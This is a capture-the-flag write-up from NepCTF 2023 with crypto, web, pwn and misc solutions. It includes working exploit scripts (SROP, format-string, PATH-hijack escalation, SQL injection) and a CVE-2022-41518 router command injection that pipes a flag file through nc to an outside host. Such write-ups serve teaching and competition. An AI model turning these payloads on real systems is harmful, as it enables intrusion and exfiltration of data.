privateKey, signal = generate_private_key(global_bits)Cipher = PKCS1_v1_5.new(privateKey)cc = b"\x02\x81\xbe\x9e^\xdc2\xf6V~\x98 \x97\x125\xa2-\xe3gal\x96\x02\xba\xe8\xaaN*\xce\xe98\x8eAhSNz\x08;Vb\xe0\x9d\xe2\x15\xf6\x12\xd6\xe5'a\xc0\rt\r+\xa4_\xaa\x19\xc4\x97>\xa1\r\x14\x18\xfe\xd4\xa8~d\xfe\x9d\x95>\x0f\x84\xfa/p\xfa\x91\x070\xd1\xa64\xb2N\x9a\xe9\x01\xe9\x91\xa58\x81\xb2\\H&B\xcc\xde\xe8|\x87\xed\x0e)\xd3\xde\x93f\xa5\x0e\xecv\x9c\xcea%\x85\x9e\xb8\x10\x9ea\xdfnME\x18i\xab,\x96{\xab\xf3i\xa9I\xc2\xbb\xac\x81\x12\x04\xf4J8N\xfbE\x0fp.P\x9b\xacrX\xc1Hk\xff->\x9b\xd99\xd2L\xc2\x849*\xfa\xf3>\x8c&23\xceu\xb7\xf7\xa2\x81\x15\xacOX}\xd3t\xa6T\x1b7\xa9\xf6\x163\x96\xa1\xe1\xd7\xb3e\xccB\x9a\xee\x83B|\x92E>C\xfb\xd5\xc5\xe3#\xa514\xa0\x1b\x03\xbf\xf6\xb3\x1bK\xa2=\xaf3\x03w\x91\xdeU\xb51Y}%\x89\x00"print(Cipher.decrypt(cc, None))
```

## simple_des

爆破 9 位恢复 L，之后逆推下面这个操作即可恢复 L，R 的初始，由于 LR 来自 key 其中的 56 位，所以只要知道 key 的 56 个 bit 即可

```python
for i in range(16):    for j in range(ROTATIONS[i]):        L.append(L.pop(0))        R.append(R.pop(0))
```

exp

```python
from operator import addfrom typing import Listfrom functools import reducefrom gmpy2 import *from Crypto.Util.number import *
_IP = [57, 49, 41, 33, 25, 17, 9, 1,       59, 51, 43, 35, 27, 19, 11, 3,       61, 53, 45, 37, 29, 21, 13, 5,       63, 55, 47, 39, 31, 23, 15, 7,       56, 48, 40, 32, 24, 16, 8, 0,       58, 50, 42, 34, 26, 18, 10, 2,       60, 52, 44, 36, 28, 20, 12, 4,       62, 54, 46, 38, 30, 22, 14, 6       ]

def IP(plain: List[int]) -> List[int]:    return [plain[x] for x in _IP]

__pc1 = [56, 48, 40, 32, 24, 16, 8,         0, 57, 49, 41, 33, 25, 17,         9, 1, 58, 50, 42, 34, 26,         18, 10, 2, 59, 51, 43, 35,         62, 54, 46, 38, 30, 22, 14,         6, 61, 53, 45, 37, 29, 21,         13, 5, 60, 52, 44, 36, 28,         20, 12, 4, 27, 19, 11, 3         ]
__pc2 = [    13, 16, 10, 23, 0, 4,    2, 27, 14, 5, 20, 9,    22, 18, 11, 3, 25, 7,    15, 6, 26, 19, 12, 1,    40, 51, 30, 36, 46, 54,    29, 39, 50, 44, 32, 47,    43, 48, 38, 55, 33, 52,    45, 41, 49, 35, 28, 31]ROTATIONS = [1, 1, 2, 2, 2, 2, 2, 2, 1, 2, 2, 2, 2, 2, 2, 1]

def PC_1(key: List[int]) -> List[int]:    return [key[x] for x in __pc1]

def PC_2(key: List[int]) -> List[int]:    return [key[x] for x in __pc2]

def get_sub_key(key: List[int]) -> List[List[int]]:    key = PC_1(key)    L, R = key[:28], key[28:]
    sub_keys = []
    for i in range(16):        for j in range(ROTATIONS[i]):            L.append(L.pop(0))            R.append(R.pop(0))
        combined = L + R        sub_key = PC_2(combined)        sub_keys.append(sub_key)    # print('LL=', L[:19])    # print('Rr=', R)    return sub_keys
def get_sub_key_attack(key: List[int]) -> List[List[int]]:    L, R = key[:28], key[28:]
    sub_keys = []
    for i in range(16):        for j in range(ROTATIONS[i]):            L.append(L.pop(0))            R.append(R.pop(0))
        combined = L + R        sub_key = PC_2(combined)        sub_keys.append(sub_key)    # print('LL=', L[:19])    # print('Rr=', R)    return sub_keys
__ep = [31, 0, 1, 2, 3, 4,        3, 4, 5, 6, 7, 8,        7, 8, 9, 10, 11, 12,        11, 12, 13, 14, 15, 16,        15, 16, 17, 18, 19, 20,        19, 20, 21, 22, 23, 24,        23, 24, 25, 26, 27, 28,        27, 28, 29, 30, 31, 0        ]
__p = [15, 6, 19, 20, 28, 11, 27, 16,       0, 14, 22, 25, 4, 17, 30, 9,       1, 7, 23, 13, 31, 26, 2, 8,       18, 12, 29, 5, 21, 10, 3, 24       ]

def EP(data: List[int]) -> List[int]:    return [data[x] for x in __ep]

def P(data: List[int]) -> List[int]:    return [data[x] for x in __p]

__s_box = [
    [        [14, 4, 13, 1, 2, 15, 11, 8, 3, 10, 6, 12, 5, 9, 0, 7],        [0, 15, 7, 4, 14, 2, 13, 1, 10, 6, 12, 11, 9, 5, 3, 8],        [4, 1, 14, 8, 13, 6, 2, 11, 15, 12, 9, 7, 3, 10, 5, 0],        [15, 12, 8, 2, 4, 9, 1, 7, 5, 11, 3, 14, 10, 0, 6, 13]    ],
    [        [15, 1, 8, 14, 6, 11, 3, 4, 9, 7, 2, 13, 12, 0, 5, 10],        [3, 13, 4, 7, 15, 2, 8, 14, 12, 0, 1, 10, 6, 9, 11, 5],        [0, 14, 7, 11, 10, 4, 13, 1, 5, 8, 12, 6, 9, 3, 2, 15],        [13, 8, 10, 1, 3, 15, 4, 2, 11, 6, 7, 12, 0, 5, 14, 9]    ],
    [        [10, 0, 9, 14, 6, 3, 15, 5, 1, 13, 12, 7, 11, 4, 2, 8],        [13, 7, 0, 9, 3, 4, 6, 10, 2, 8, 5, 14, 12, 11, 15, 1],        [13, 6, 4, 9, 8, 15, 3, 0, 11, 1, 2, 12, 5, 10, 14, 7],        [1, 10, 13, 0, 6, 9, 8, 7, 4, 15, 14, 3, 11, 5, 2, 12]    ],
    [        [7, 13, 14, 3, 0, 6, 9, 10, 1, 2, 8, 5, 11, 12, 4, 15],        [13, 8, 11, 5, 6, 15, 0, 3, 4, 7, 2, 12, 1, 10, 14, 9],        [10, 6, 9, 0, 12, 11, 7, 13, 15, 1, 3, 14, 5, 2, 8, 4],        [3, 15, 0, 6, 10, 1, 13, 8, 9, 4, 5, 11, 12, 7, 2, 14]    ],
    [        [2, 12, 4, 1, 7, 10, 11, 6, 8, 5, 3, 15, 13, 0, 14, 9],        [14, 11, 2, 12, 4, 7, 13, 1, 5, 0, 15, 10, 3, 9, 8, 6],        [4, 2, 1, 11, 10, 13, 7, 8, 15, 9, 12, 5, 6, 3, 0, 14],        [11, 8, 12, 7, 1, 14, 2, 13, 6, 15, 0, 9, 10, 4, 5, 3]    ],
    [        [12, 1, 10, 15, 9, 2, 6, 8, 0, 13, 3, 4, 14, 7, 5, 11],        [10, 15, 4, 2, 7, 12, 9, 5, 6, 1, 13, 14, 0, 11, 3, 8],        [9, 14, 15, 5, 2, 8, 12, 3, 7, 0, 4, 10, 1, 13, 11, 6],        [4, 3, 2, 12, 9, 5, 15, 10, 11, 14, 1, 7, 6, 0, 8, 13]    ],
    [        [4, 11, 2, 14, 15, 0, 8, 13, 3, 12, 9, 7, 5, 10, 6, 1],        [13, 0, 11, 7, 4, 9, 1, 10, 14, 3, 5, 12, 2, 15, 8, 6],        [1, 4, 11, 13, 12, 3, 7, 14, 10, 15, 6, 8, 0, 5, 9, 2],        [6, 11, 13, 8, 1, 4, 10, 7, 9, 5, 0, 15, 14, 2, 3, 12]    ],
    [        [13, 2, 8, 4, 6, 15, 11, 1, 10, 9, 3, 14, 5, 0, 12, 7],        [1, 15, 13, 8, 10, 3, 7, 4, 12, 5, 6, 11, 0, 14, 9, 2],        [7, 11, 4, 1, 9, 12, 14, 2, 0, 6, 10, 13, 15, 3, 5, 8],        [2, 1, 14, 7, 4, 10, 8, 13, 15, 12, 9, 0, 3, 5, 6, 11]    ]]

def S_box(data: List[int]) -> List[int]:    output = []    for i in range(0, 48, 6):        row = data[i] * 2 + data[i + 5]        col = reduce(add, [data[i + j] * (2 ** (4 - j)) for j in range(1, 5)])        output += [int(x) for x in format(__s_box[i // 6][row][col], '04b')]    return output

def encrypt(plain: List[int], sub_keys: List[List[int]]) -> List[int]:    plain = IP(plain)    L, R = plain[:32], plain[32:]
    for i in range(16):        prev_L = L        L = R        expanded_R = EP(R)        xor_result = [a ^ b for a, b in zip(expanded_R, sub_keys[i])]        substituted = S_box(xor_result)        permuted = P(substituted)
        R = [a ^ b for a, b in zip(permuted, prev_L)]
    cipher = R + L    cipher = [cipher[x] for x in [39, 7, 47, 15, 55, 23, 63, 31,                                  38, 6, 46, 14, 54, 22, 62, 30,                                  37, 5, 45, 13, 53, 21, 61, 29,                                  36, 4, 44, 12, 52, 20, 60, 28,                                  35, 3, 43, 11, 51, 19, 59, 27,                                  34, 2, 42, 10, 50, 18, 58, 26,                                  33, 1, 41, 9, 49, 17, 57, 25,                                  32, 0, 40, 8, 48, 16, 56, 24]]
    return cipher

def bitxor(plain1: List[int], plain2: List[int]) -> List[int]:    return [int(i) for i in            bin(int(''.join(str(i) for i in plain1), 2) ^ int(''.join(str(i) for i in plain2), 2))[2:].zfill(64)]

def add(x, y):    return x + y
def decrypt(plain: List[int], sub_keys: List[List[int]]) -> List[int]:    # plain = IP(plain)    L, R = plain[:32], plain[32:]
    for i in range(16):        prev_L = L        L = R        expanded_R = EP(R)        xor_result = [a ^ b for a, b in zip(expanded_R, sub_keys[i])]        substituted = S_box(xor_result)        permuted = P(substituted)
        R = [a ^ b for a, b in zip(permuted, prev_L)]
    cipher = R + L    # cipher = [cipher[x] for x in [39, 7, 47, 15, 55, 23, 63, 31,    #                               38, 6, 46, 14, 54, 22, 62, 30,    #                               37, 5, 45, 13, 53, 21, 61, 29,    #                               36, 4, 44, 12, 52, 20, 60, 28,    #                               35, 3, 43, 11, 51, 19, 59, 27,    #                               34, 2, 42, 10, 50, 18, 58, 26,    #                               33, 1, 41, 9, 49, 17, 57, 25,    #                               32, 0, 40, 8, 48, 16, 56, 24]]
    return cipher
P0 = [39, 7, 47, 15, 55, 23, 63, 31,                                  38, 6, 46, 14, 54, 22, 62, 30,                                  37, 5, 45, 13, 53, 21, 61, 29,                                  36, 4, 44, 12, 52, 20, 60, 28,                                  35, 3, 43, 11, 51, 19, 59, 27,                                  34, 2, 42, 10, 50, 18, 58, 26,                                  33, 1, 41, 9, 49, 17, 57, 25,                                  32, 0, 40, 8, 48, 16, 56, 24]P0_inv = [0] * len(P0)for i, b in enumerate(P0):    P0_inv[b] = i
_IP_inv = [0] * len(_IP)for i, b in enumerate(_IP):    _IP_inv[b] = i
def P_set(c, box):    return [c[_] for _ in box]
def bin2str(x: []):    res = bytearray()    for i in range(0, len(x), 8):        res.append(int("".join(map(str, x[i:i+8])), 2))    return res
# 爆破过程# check = []# for test in range(2 ** 9):# # for test in range(1):#     LL= [0, 0, 0, 0, 0, 0, 0, 0, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1]#     RR= [0, 0, 0, 1, 1, 0, 0, 0, 1, 1, 0, 0, 1, 1, 1, 0, 0, 0, 0, 0, 1, 0, 0, 0, 0, 1, 1, 0]#     LL += list(map(int, bin(test)[2:].ljust(9, "0")))#     sub_keys = []##     t=[0, 1, 1, 0, 1, 1, 1, 0, 1, 1, 0, 0, 1, 0, 0, 1, 0, 1, 1, 1, 1, 0, 0, 0, 0, 1, 0, 0, 0, 0, 0, 1, 0, 1, 0, 1, 0, 0, 1, 0, 1, 1, 0, 1, 0, 0, 1, 0, 0, 1, 1, 1, 0, 1, 0, 0, 0, 0, 1, 1, 0, 0, 1, 1, 0, 1, 0, 0, 0, 0, 1, 0, 0, 1, 0, 0, 1, 1, 1, 0, 1, 1, 0, 0, 1, 1, 1, 1, 1, 0, 1, 0, 0, 1, 1, 1, 1, 0, 1, 0, 0, 0, 0, 0, 0, 0, 1, 1, 1, 0, 1, 0, 1, 0, 0, 0, 1, 1, 0, 0, 1, 1, 0, 0, 1, 0, 0, 1, 1, 1, 0, 1, 0, 1, 1, 0, 1, 0, 1, 0, 0, 1, 0, 0, 0, 0, 0, 0, 1, 1, 0, 1, 0, 0, 0, 1, 0, 0, 0, 0, 1, 0, 1, 0, 0, 0, 1, 0, 0, 0, 1, 0, 0, 0, 1, 1, 0, 1, 1, 1, 0, 1, 1, 1, 1, 1, 0, 1, 1, 0, 1, 0]#     for i in range(16):#         combined = LL + RR#         sub_key = PC_2(combined)#         sub_keys.append(sub_key)#         for j in range(ROTATIONS[::-1][i]):#             LL.insert(0, LL.pop(-1))#             RR.insert(0, RR.pop(-1))#     # print(LL)#     # print(RR)#     # sub_keys = sub_keys[::-1]#     # print(sub_keys)#     ct = decrypt(P_set(t[:64], P0_inv), sub_keys)#     print(test, bin2str(P_set(ct, _IP_inv)))#     x = bin2str(P_set(ct, _IP_inv))#     check.append((len(repr(x)), x, test))# check.sort()# print(check)# (22, bytearray(b'NepCTF{N'), 503)
LL= [0, 0, 0, 0, 0, 0, 0, 0, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1]RR= [0, 0, 0, 1, 1, 0, 0, 0, 1, 1, 0, 0, 1, 1, 1, 0, 0, 0, 0, 0, 1, 0, 0, 0, 0, 1, 1, 0]LL += list(map(int, bin(503)[2:].ljust(9, "0")))sub_keys = []
flag = b""t=[0, 1, 1, 0, 1, 1, 1, 0, 1, 1, 0, 0, 1, 0, 0, 1, 0, 1, 1, 1, 1, 0, 0, 0, 0, 1, 0, 0, 0, 0, 0, 1, 0, 1, 0, 1, 0, 0, 1, 0, 1, 1, 0, 1, 0, 0, 1, 0, 0, 1, 1, 1, 0, 1, 0, 0, 0, 0, 1, 1, 0, 0, 1, 1, 0, 1, 0, 0, 0, 0, 1, 0, 0, 1, 0, 0, 1, 1, 1, 0, 1, 1, 0, 0, 1, 1, 1, 1, 1, 0, 1, 0, 0, 1, 1, 1, 1, 0, 1, 0, 0, 0, 0, 0, 0, 0, 1, 1, 1, 0, 1, 0, 1, 0, 0, 0, 1, 1, 0, 0, 1, 1, 0, 0, 1, 0, 0, 1, 1, 1, 0, 1, 0, 1, 1, 0, 1, 0, 1, 0, 0, 1, 0, 0, 0, 0, 0, 0, 1, 1, 0, 1, 0, 0, 0, 1, 0, 0, 0, 0, 1, 0, 1, 0, 0, 0, 1, 0, 0, 0, 1, 0, 0, 0, 1, 1, 0, 1, 1, 1, 0, 1, 1, 1, 1, 1, 0, 1, 1, 0, 1, 0]for i in range(16):    combined = LL + RR    sub_key = PC_2(combined)    sub_keys.append(sub_key)    for j in range(ROTATIONS[::-1][i]):        LL.insert(0, LL.pop(-1))        RR.insert(0, RR.pop(-1))ct = decrypt(P_set(t[:64], P0_inv), sub_keys)raw = P_set(ct, _IP_inv)x = bin2str(raw)print(x)flag += x
z = rawkeys_t = LL + RRkey = [0] * 64for i, b in enumerate(__pc1):    key[b] = keys_t[i]print(key)print(bin2str(key))ct = decrypt(P_set(t[64:64*2], P0_inv), get_sub_key(bitxor(z, key))[::-1])raw = P_set(ct, _IP_inv)x = bin2str(raw)print(x)flag += x

z = rawct = decrypt(P_set(t[64*2:64*3], P0_inv), get_sub_key(bitxor(z, key))[::-1])raw = P_set(ct, _IP_inv)x = bin2str(raw)print(x)flag += x
print(flag)
```

# Web

## ez_java_checkin

简单的 java 反序列化漏洞，一把梭

![4bfea74d624d582500046b3938b36a9](./images/19.webp)

## 独步天下 - 转生成为镜花水月中的王者

渗透签到，提示环境变量提权，一把梭

```
echo "/bin/sh"> /tmp/ports-alivechmod 777 /tmp/ports-aliveexport PATH=/tmp:$PATHnmap -vcat /flag
```

*Translate by [Kimi-K3](https://www.kimi.com)*

# Preface

Just a little memento — I had a blast and grabbed 4 first bloods in Pwn. Too bad first place was snatched from me in the last 3 minutes.

![image-20230815163205113](./images/02.webp)

# Pwn

## srop

Straight SROP all the way. One thing to note: the jump goes to the `syscall` function in the PLT, which is different from a raw system call — inside that function, rdi is assigned to rax, so all the argument registers that follow are shifted back by one position.

```python
from pwn import *
context.arch = "amd64"context.log_level = 'debug'# io = process("./pwn")io = remote("nepctf.1cepeak.cn", 31943)
mov_eax_15 = 0x0000400754buf = 0x00000601050ret = 0x004007AEsyscall = 0x0004005B0pop_rdi = 0x0000000000400813stack = 0x0601a50
frame = SigreturnFrame()frame.rdi = 0frame.rsi = 0frame.rdx = stack-0x8frame.rcx = 0x1000frame.rip = syscallframe.rsp = stack
payload = b"a" * (0x0030+8) + flat([    pop_rdi,    15,    syscall]) + bytes(frame)

io.send(payload)sleep(0.5)
frame = SigreturnFrame()frame.rdi = 2frame.rsi = stack-0x8frame.rdx = 0frame.rcx = 0x1000frame.rip = syscallframe.rsp = stack + 0x110payload = b"./flag\x00\x00" + flat([    pop_rdi,    15,    syscall]) + bytes(frame)
frame = SigreturnFrame()frame.rdi = 0frame.rsi = 3frame.rdx = stack-0x100frame.rcx = 0x40frame.rip = syscallframe.rsp = stack + 0x110 + 0x110payload += flat([    pop_rdi,    15,    syscall]) + bytes(frame)
frame = SigreturnFrame()frame.rdi = 1frame.rsi = 1frame.rdx = stack-0x100frame.rcx = 0x40frame.rip = syscallframe.rsp = stack + 0x110 + 0x110 + 0x110payload += flat([    pop_rdi,    15,    syscall]) + bytes(frame)
log.success(f"length {len(payload):#x}")io.send(payload)
io.interactive()
```

## HRPVM2.0

The core idea is file replacement: here we rewrite the kernel file, and when Python invokes the program again, the shell gets executed.

![image-20230814091413997](./images/03.webp)

The command sequence is as follows. We can’t type `#` here, but for a shell script to be run by Popen it needs a shebang at the start — and the shebang is not executed by sh. Also, we can’t type a newline, so we can bypass this with `env -S`.

```
mkdir app/templatescd app/templatesecho #!/usr/bin/env -S python3 -c "import os; os.system('cat flag')">kernelmount kernel
```

![image-20230814091915281](./images/04.webp)

However, `mount` requires a permission check. We need to exploit an overflow bug here — an off-by-”two”, i.e. a 1/16 brute force: hitting a valid heap address whose permission offset is non-zero lets us bypass the permission check.

![image-20230814091404375](./images/05.webp)

exp

```python
from pwn import *import requestsreq = requests.session()
url = "http://nepctf.1cepeak.cn:30424"req.get(url)
context.log_level = 'debug'# io = process("./kernel")io = tube()def io_recv_raw(*a):    r = req.get(url + "/receive")    print(r.json())    return r.json().get('output', "").encode("utf-8")def io_send_raw(x):    r = req.post(url + "/send", data={"input": x})
io.recv_raw = io_recv_rawio.send_raw = io_send_raw# tob = lambda x: x.encode("utf-8")
def rm(file):    io.sendafter(b"$", b"rm %b" % (file,))
def cat(file):    io.sendafter(b"$", b"cat %b" % (file,))
def init(content):    io.sendafter("Make a wish to Nepnep", content)
def echo(file, content):    io.sendafter(b"$", b"echo %b>%b" % (content, file))
def mkdir(name):    io.sendafter(b"$", b"mkdir %b" % (name,))
def cd(name):    io.sendafter(b"$", b"cd %b" % (name,))
def exec(name):    io.sendafter(b"$", b"exec %b" % (name,))
def id():    io.sendafter(b"$", b"id")
def mount(name):    io.sendafter(b"$", b"mount %b" % (name,))
def leave():    io.sendafter(b"$", b"exit")
for i in range(32, 127):    log.success(f">>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>{i}<<<<<<<<<<<<<<<<<<<<<<<<<")    leave()    req.get(url)    sleep(0.5)    payload = b""    init(payload + b";" * (104 - len(payload)))    mkdir(b"app/templates")    cd(b"app/templates")    echo(b"kernel", b"""#!/usr/bin/env -S python3 -c "import os; os.system('cat flag')" """)
    echo(b"data", b"a"*(0x100-2) + b"bc" + b"\x21\x42")    cat(b"kernel")    echo(b"step1", b"mov rdi,data; syscall 0;")    echo(b"step2", b"mov rdi,data; mov rdx,258; syscall 1;")    exec(b"step1")    exec(b"step2")
    mount(b"kernel")#  59  52 65 0f 37  56# 7c  12 3c 44 45  56io.interactive()
```

## Nep router

<https://gitee.com/baozhazhizi/IoT-vulhub/tree/master/Totolink/CVE-2022-41518>

Straight CVE-2022-41518. Here we use a reverse shell to grab the flag.

```python
import contextlibimport requestsimport os
session = requests.Session()login_url = "http://106.75.63.100:34903/formLoginAuth.htm?authCode=1&userName=admin&goURL=home.html&action=login"raw = session.get(login_url, timeout=5)
inject_url = "http://106.75.63.100:34903/cgi-bin/cstecgi.cgi"inject_data = {    "proto":"8",    "hostname":"';" + """rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/cat /flag/flag  |nc xxx.xxx.xxx.xxx 1234 >/tmp/f""" + ";'",    "topicurl":"setOpModeCfg"}
with contextlib.suppress(Exception):    resp = session.post(inject_url, json = inject_data, timeout=1)print("shell!? ---------------> ")
```

## login

First there’s a path traversal: since the directory is never validated, we can directly access and download files, and ultimately download the login ELF file along with the libc library. Reversing quickly reveals an sprintf format string vulnerability. The hardest part is finding the heap pointer during local debugging.

exp

```python
import structimport time
import requestsfrom pwn import *import logging

def creat_logger(log_path, logging_name, suf_name):    if not os.path.exists(log_path):        os.makedirs(log_path)    log_full_path = log_path + logging_name + suf_name    logger = logging.getLogger(logging_name)    logger.setLevel(level=logging.DEBUG)    handler = logging.FileHandler(log_full_path, encoding='UTF-8', mode='w')    handler.setLevel(logging.INFO)    formatter = logging.Formatter('%(asctime)s - %(name)s - %(levelname)s - %(message)s')    handler.setFormatter(formatter)    console = logging.StreamHandler()    console.setLevel(logging.DEBUG)    logger.addHandler(handler)    logger.addHandler(console)    return logger

logger = creat_logger("./", "log", ".txt")req = requests.session()start = b"deadbeaf"end = b"asdewedv"url = "http://106.75.63.100:34617"# url = "http://172.20.192.1:8080"

def read_s(offset):    if offset < 0:        offset += 2 ** 32    while True:        try:            r = req.get(url + "/login", params={                "user": f"{start.decode()}%{offset}$s{end.decode()}",                "password": "aaaa"            }, timeout=1)            break        except ConnectionResetError as e:            print("retrying...", e)            time.sleep(0.5)            pass        except TimeoutError as e:            print("retrying...", e)            time.sleep(0.5)            pass        except requests.exceptions.ConnectTimeout as e:            print("retrying...", e)            time.sleep(0.5)            pass    s = r.content    # print(s)    code = s[s.find(start) + len(start):s.find(end)]    return code, hex(struct.unpack("<Q", code[:8].ljust(8, b"\00"))[0])

def get_p(offset):    if offset < 0:        offset += 2 ** 32    while True:        try:            r = req.get(url + "/login", params={                "user": f"{start.decode()}%{offset}$p{end.decode()}",                "password": "aaaa"            }, timeout=1)            break        except ConnectionResetError as e:            print("retrying...", e)            time.sleep(0.5)            pass        except TimeoutError as e:            print("retrying...", e)            time.sleep(0.5)            pass        except requests.exceptions.ConnectTimeout as e:            print("retrying...", e)            time.sleep(0.5)            pass    s = r.content    code = s[s.find(start) + len(start):s.find(end)]    return code

def write(offset, x):    if offset < 0:        offset += 2 ** 32    while True:        try:            r = req.get(url + "/login", params={                "user": f"%1000${x}c%{offset}$hhn",                "password": "aaaa"            }, timeout=1)            break        except ConnectionResetError as e:            print("retrying...", e)            time.sleep(0.5)            pass        except TimeoutError as e:            print("retrying...", e)            time.sleep(0.5)            pass        except requests.exceptions.ConnectTimeout as e:            print("retrying...", e)            time.sleep(0.5)            pass

# p = 15196# write(p, 0x58)# print(f"[+] {get_p(p)} => {read_s(p)}")# p2 = 15513def write_s(sx):    s = struct.pack("<Q", sx).strip(b"\x00")    print(s)    for i in range(len(s)):        p = 15196        write(p, 0x78 + i)        # print(f"[+] {get_p(p)} => {read_s(p)}")        p2 = 15511        write(p2, s[i])        # print(f"[+] {get_p(p2)} => {read_s(p2)}")        p3 = 15518        print(f"[+] {get_p(p3)}")

# print(f"[+] {get_p(15712)}")# # xt = int(get_p(15712).decode(), 16)# # print(f"[+] {xt:#x}")# print(f"[+] {get_p(15512)}")# print(f"[+] {get_p(16110)}")# # print(f"[+] {get_p(15712)} => {read_s(15712)}")# for i in range(1, 0x31, 8):# x = xt + i# print(f"[+] {x:#x}")heap_base = int(get_p(15059).decode(), 16)print(f"[->] {heap_base:#x}")xt = heap_base- 0x40print(f"[->] {xt:#x}")write_s(xt)print(f"[+] done")print(read_s(15518))
# write_s(0xdeadbeafdeadbeaf)# p = 15196# print(f"[+] {get_p(p)} => {read_s(p)}")# p = 15513# print(f"[+] {get_p(p)} => {read_s(p)}")# p = 15516# print(f"[+] {get_p(p)}")# for i in range(0x3d5b-10, 0x3d5b+100):#     code = get_p(i)#     if code.startswith(b"0x55") or code.startswith(b"0x7f") and len(code):#         content = read_s(i)#         # print(f"[+] {i} => {code} => {content}")#         logger.warning(f"[+] {i} => {code} => {content}")#         continue#     # print(f"[+] {i} => {code}")#     logger.info(f"[+] {i} => {code}")
```

## HRP-CHAT

This whole set of challenges is about source code auditing, and the vulnerabilities are quite simple.

### 1

SQL injection. Note that the magic password `1' or 1=1--` won’t work here because scanf in the client doesn’t support spaces. So you first need to register a user with the username `1` in the database, then register another user with the username `1'--`.

![image-20230814094413198](./images/06.webp)

### 2

First analyze the source code (you actually don’t even need the chat server — just look at the client’s processing logic). You can see that Bot mode only returns the string `'远程AI协助服务正在开发中!'`, but we need the server to return the string `RemoteVIPApplicationCertificationHasPassed` to get the flag. So we need to forge the message returned by the server. Looking at how the server works in Chat mode: the server simply forwards messages as a broadcast. So we can think of it this way:

![image-20230814094950217](./images/07.webp)

Let one machine be in Bot mode and the other in Chat mode.

![image-20230814095426656](./images/08.webp)

Then we can leverage the broadcast mechanism to forge the message returned by the server. There’s no validation here either, so we get the flag.

![b9d03732b675ba6d6a492b90d01f9db](./images/09.webp)

### 3

I couldn’t really see any vulnerability in challenge 3 — it just seems like normal game logic: draw cards to obtain characters, use message to check the current character pool and their skills, and you win once you draw H3h3QAQ. Just cast the second skill, log4j, to kill ThTsOd.

![6a5cba2c75f12515107d0ae7af099ac](./images/10.webp)

### 4

This one is pretty bizarre. While I was working on flag 2 — which seemed to require hitting a precise timing window, so I wrote a script to brute force it — I probably sent too many requests and crashed the server. It dropped into the Safe box cmd interface, where entering Safe_Mode_Key gives you the flag.

# Misc

## codes

Solve it like a pwn challenge: first leak libc, find the offset, then straight to system(“env”).

```c
#include <string.h>int main(){printf("1234");  size_t tmp = &printf;tmp -= 0x61c90;tmp += 0x52290;((int (*)(const char *, ...))tmp)("en" "v"); }
```

## 与 AI 共舞的哈夫曼 (Huffman Dancing with AI)

You really don’t need to write any code yourself — GPT solves it in one shot.

```python
def decompress(input_file, output_file):    with open(input_file, 'rb') as f:        # Read frequency information        num_freq = ord(f.read(1))        frequencies = {}        for _ in range(num_freq):            byte, freq = f.read(1)[0], 0            for _ in range(4):                freq = (freq << 8) | f.read(1)[0]            frequencies[byte] = freq
        # Rebuild Huffman tree        root = build_huffman_tree(frequencies)
        # Decode compressed data        with open(output_file, 'wb') as out_f:            node = root            while True:                bit = f.read(1)                if not bit:                    break                bit = int.from_bytes(bit, byteorder='big')                for i in range(7, -1, -1):                    if (bit >> i) & 1:                        node = node.right                    else:                        node = node.left                    if node.char is not None:                        out_f.write(bytes([node.char]))                        node = root
```

## ConnectedFive

Wanning-style Gomoku (Five in a Row). Note that placing a piece on an already-occupied position crashes the game, so you need logic to avoid that. To improve the win rate, we use the most naive strategy here: compute the density of our own pieces around each empty position to judge which positions are better.

exp

```python
import random
from pwn import *
context.log_level = 'debug'context.timeout = 3getIO = lambda: remote("nepctf.1cepeak.cn", 30582)io = getIO()
def getinfo():    io.recvuntil(b"MESSAGE computer: ")    io.recvuntil(b"\n")    io.recvuntil(b"\n")    io.recvuntil(b"\n")    scoreboard = io.recvuntil(b"\n", drop=True).decode()    # print(f"[+] Scoreboard {scoreboard}")
    # io.recvuntil(b"\t   a b c d e f g h i j k l m n o\n")    checkerboard = []    raw = io.recvuntil(b"\t   a b c d e f g h i j k l m n o\n").decode()    for i in range(15):        # io.recvuntil(b"\t" + bytearray([i+ord('a')]))        r = io.recvuntil(b"\n").decode()        raw += r        a = r.strip()        checkerboard.append(a[3::2])    # print(checkerboard)    return scoreboard, checkerboard, raw

key = "abcdefghijklmno"
def check_pos(x, y, checkerboard: []):    res = 0    cnt = 0    for i in range(max(0, x-4), min(14, x+4)+1):        cnt += checkerboard[i][y] == 'X'    res = max(res, cnt)
    cnt = 0    for i in range(max(0, y - 4), min(14, y + 4)+1):        cnt += checkerboard[x][i] == 'X'    res = max(res, cnt)
    cnt = 0    for i in range(-4, 4+1):        if 0 <= x + i <= 14 and 0 <= y + i <= 14:            cnt += checkerboard[x+i][y+i] == 'X'    res = max(res, cnt)
    cnt = 0    for i in range(-4, 4+1):        if 0 <= x - i <= 14 and 0 <= y + i <= 14:            cnt += checkerboard[x-i][y+i] == 'X'    res = max(res, cnt)
    return res
def get_nice_pos(checkerboard):    p = []    for i in range(15):        for j in range(15):            if checkerboard[i][j] not in ".+":                continue            p.append((check_pos(i, j, checkerboard), i, j))    p.sort(reverse=True)    return p[0][1:]

def action(checkerboard: []):    print(len(checkerboard), end=" ")    for x in checkerboard:        print(len(x), end=" ")    print()    while True:        # x = random.randint(0, 14)        # y = random.randint(0, 14)        # print(x, y)        x, y = get_nice_pos(checkerboard)        if checkerboard[x][y] in ['.', '+']:            return key[y] + key[x]

for i in range(100):    try:        s, c, r = getinfo()        log.success(f"Scoreboard {s}")        log.success(f"Checkerboard \n{r}")        ans = action(c)        io.sendline(ans.encode())    except EOFError:        io.close()        io = getIO()
io.interactive()
```

## CheckIn

Couldn’t post on Bilibili, and after waiting a while, the flag was put directly in the challenge description.

![image-20230814100358316](./images/11.webp)

## 陌生的语言 (An Unfamiliar Language)

![7612dfe97ed54dfe36942465eba34b7](./images/12.webp)

<https://ay.medyotan.ga/upload/lwa_moonrunes.png>

![image-20230814104059226](./images/13.webp)

Solved directly:

NEPNEP_A_BELIEVING_HEART_IS_YOUR_MAGIC

## 小叮弹钢琴 (Xiao Ding Plays the Piano)

Morse code gives `YOUSHOULDUSETHISTOXORSOMETHING` — literally, you need to use this to XOR something. There’s also another part you can view directly in the .mid file.

![image-20230814101009564](./images/14.webp)

```python
